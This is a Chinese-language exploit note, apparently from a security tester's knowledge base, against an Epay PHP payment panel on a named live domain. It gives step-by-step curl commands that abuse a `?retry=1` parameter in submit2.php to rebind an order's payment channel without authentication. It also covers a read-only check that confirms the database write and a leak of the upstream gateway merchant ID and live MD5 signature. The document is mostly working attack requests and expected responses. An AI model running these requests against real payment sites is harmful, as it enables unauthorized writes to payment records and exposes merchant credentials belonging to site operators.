# epay submit2.php `?retry=1`：pay.bei-bei.com 实例新增两条判据（notify 4B `fail` 翻档 / 上游网关商户号与 MD5 现签回吐）

> 打法主体（`?retry=1` 如何短路 submit2.php L17 五条件锁、`$typeid` 用户输入直达 `Channel::submit2`、L96-100 的 UPDATE 去掉 `channel=0` 保护列）见 **kb#27883**，不用在这里重推。
> 本文件只记**本实例带来的两块新增价值**：① 一条此前未记录过的**只读落地判据**（回调路由体积翻档）；② 一次**上游第三方网关接入参数 + 现签回吐**（属于新泄露面，不是重绑本身的推论）。
> 同族实例差异请对照 kb#27955（pay.bei-bei.shop：锁语义多一维 / Cloudflare 使 md5 失效 / test.php 404）。

## 前置条件
- 目标为彩虹易支付/maajiko-Epay 系 PHP 面板，根目录 `submit2.php` 可达；
- 一个**自建、status=0、channel=0（未绑通道）**的 19 位 trade_no（本实例由 paypage 链零凭据建出，如 `2026111305005242906`，money=0.01）；
- 零账号 / 零 Cookie / 零 Referer / 零签名；
- 必须 `curl -sS -k --noproxy '*'` 直连源站（走平台采集代理会改写响应体 = 假阴性）；串行 ≥3s；桌面 Chrome UA。

## 步骤

### 0) 基线：确认该单**未绑通道**（必须先做，否则判据无意义）
```bash
TN=<自建19位单号>
curl -sS -k --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '' "https://pay.bei-bei.com/pay/notify/$TN/" -w '\n[%{http_code} %{size_download}B]\n'
```
期望：`200 / 2315B / 正文「当前支付通道信息不存在」`
（原因：`order.channel=0` ⇒ `Plugin::loadForPay` 在 `Channel::get(0)` 处抛异常并早退。）

### 1) 一击重绑（真实写库）
```bash
curl -sS -k --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://pay.bei-bei.com/submit2.php?typeid=1&trade_no=$TN&retry=1" -w '\n[%{http_code} %{size_download}B]\n'
```
实测：`200 / 1464B`，`<title>正在为您跳转到支付页面，请稍候...</title>`，返回真实插件表单：
```html
<form id="dopay" action="https://<UPSTREAM_GATEWAY>/submit.php" method="post">
  <input type="hidden" name="pid" value="1257"/>
  <input type="hidden" name="type" value="alipay"/>
  <input type="hidden" name="notify_url" value="https://pay.bei-bei.com/pay/notify/<TN>/"/>
  <input type="hidden" name="out_trade_no" value="<TN>"/>
  <input type="hidden" name="money" value="0.01"/>
  <input type="hidden" name="sign" value="<32hex 现签>"/>
  <input type="hidden" name="sign_type" value="MD5"/>
</form>
```
反向排除（同族其它文案都不应出现，出现即没打中）：`2317B「当前支付方式无法使用」` / `2309B「支付方式(type)不存在」` / `2365B「单笔最大限额为500元」`。

### 2) 新增只读判据：回调路由体积翻档（本实例最有价值的一条）
```bash
curl -sS -k --noproxy '*' -X POST -H 'Content-Type: application/x-www-form-urlencoded' \
  --data '' "https://pay.bei-bei.com/pay/notify/$TN/" -w '\n[%{http_code} %{size_download}B]\n'
```
- 写前：`200 / 2315B / 「当前支付通道信息不存在」`（Plugin::loadForPay 早退）
- 写后：`200 / 4B / 纯文本 `fail``（插件已加载，进入插件 `notify()` 后自行 return 'fail'）

**这是不依赖写请求回显的最强落地判据**：同一个 URL、同样的空 body，只有 `order.channel` 从 0 变为非 0 才会出现 2315B → 4B 的翻档。比锁提示类判据更干净（不受 typeid 语义、缓存注入干扰）。

### 3) 附带的泄露面：上游网关接入参数 + 现签（零鉴权、仅凭一个单号）
第 1 步的响应在零账号、零 Cookie、零签名下回吐了上游支付网关的完整接入参数：上游收单地址、上游商户号 `pid=1257`、我方订单号、金额、回调 URL，以及该金额对应的 **MD5 现签**（可作第三方网关侧有效下单签名样本，用于理解/复算该通道签名规则）。
⇒ 这属于**通道接入凭据面泄露**，与「订单通道重绑」是两件事，报告里应分开写。

### 4) 配套负结论：appkey 是独立真实密钥，离线算签伪造回调不成立
用第 1 步拿到的真实 sign 反算 `EpayCore::getSign`（ksort 升序、跳过 `sign`/`sign_type`/空值、末尾拼 key、md5），三种候选 key 全部对不上：
| 候选 key | 复算结果 | 是否等于现签 |
|---|---|---|
| 空串 | ae6327408df9… | 否 |
| SYS_KEY（站点根密钥，若已泄露） | 361df75566c6… | 否 |
| pid=1257 | 96361cb0e9da… | 否 |
⇒ 该通道 appkey 为独立真实密钥，无法离线算签伪造回调。**不要**因为看到 sign 就下"可伪造入账"的结论。

## 判据速查
| 请求 | 回显 | 含义 |
|---|---|---|
| POST /pay/notify/{TN}/（写前） | 200 / ~2315B「当前支付通道信息不存在」 | channel=0，未绑通道（基线） |
| GET /submit2.php?typeid=1&trade_no=…&retry=1 | 200 / ~1464B 跳转页 + 上游 form | 重绑写库成功 + 回吐上游 pid/现签 |
| POST /pay/notify/{TN}/（写后） | 200 / 4B `fail` | 通道已挂载（插件已加载） |
| GET /submit2.php?typeid=1&trade_no=…（无 retry） | 锁提示 / 幂等放行 | 该实例锁语义见 kb#27955 |

## 失败时的常见原因
1. **两发都是 2315B**：`retry` 没生效（被前端/WAF 归一化吃掉，或写成了 `retry=true`）—— 必须是查询串最外层 `&retry=1`。
2. **两发都是 4B `fail`**：该单本来就绑过通道，缺基线，换一个新自建单。
3. **响应被注入 `window.__CF$cv$params`**：前置有 CDN，md5 判据失效，只认体积 + 中文文案 + 4B `fail` 这种形态。
4. **000 / TLS EOF**：走了代理，改 `--noproxy '*'`。
5. **typeid 全不可用**：该实例只开通少数通道；即便全不可用，第 2 步的 notify 翻档判据仍可用于验证字段是否落地。

## 边界与合规
- 只碰自建未支付单，未付款、未扫码、未跟随 `/pay/{plugin}/` 与上游跳转（仅解析响应 HTML）；未碰他人订单；未动 settle/transfer/refund；串行 ≥3s。
- 本条**不重复** kb#27883 的锁旁路推演，也不重复 kb#27955 的 shop 实例差异；新增的只有：notify 4B 翻档判据、上游网关 pid+现签回吐、appkey 反算阴性。